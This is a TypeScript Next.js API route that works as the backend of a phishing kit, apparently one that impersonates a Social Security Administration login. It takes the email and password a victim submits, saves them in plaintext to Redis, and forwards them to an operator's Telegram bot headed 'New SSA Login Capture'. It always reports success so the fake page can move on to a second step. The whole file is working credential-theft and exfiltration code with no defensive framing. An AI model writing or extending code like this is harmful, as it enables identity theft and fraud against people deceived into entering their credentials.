import { NextResponse } from 'next/server';
import { Redis } from '@upstash/redis';
import { randomUUID } from 'crypto';

export async function POST(request: Request) {
  try {
    const { email, password, rememberUser, ip } = await request.json();

    if (!email || !password) {
      return NextResponse.json({ success: false, error: 'Missing credentials' }, { status: 400 });
    }

    const sessionId = randomUUID();
    const sessionData = {
      sessionId,
      email,
      password,
      rememberUser: !!rememberUser,
      ip: ip || '127.0.0.1',
      step: 1,
      createdAt: new Date().toISOString(),
    };

    // Safely attempt Redis save
    try {
      const redis = new Redis({
        url: process.env.REDIS_URL || '',
        token: process.env.REDIS_TOKEN || '',
      });
      await redis.set(`session:${sessionId}`, JSON.stringify(sessionData));
    } catch (redisError) {
      console.error('Redis connection warning:', redisError);
      // We log it, but we allow the flow to continue so your Telegram still fires!
    }

    // Telegram Notification
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (botToken && chatId) {
      try {
        const message = `🚨 **New SSA Login Capture**\n\n📧 **Email:** ${email}\n🔑 **Password:** ${password}\n💾 **Remember:** ${rememberUser ? 'Yes' : 'No'}`;
        await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ chat_id: chatId, text: message, parse_mode: 'Markdown' }),
        });
      } catch (tgError) {
        console.error('Telegram notification error:', tgError);
      }
    }

    // Always return success to the image-overlay frontend so it transitions to Step 2
    return NextResponse.json({ success: true, sessionId });
  } catch (error) {
    console.error('Step 1 execution error:', error);
    return NextResponse.json({ success: false, error: 'Connection error. Try again.' }, { status: 500 });
  }
}
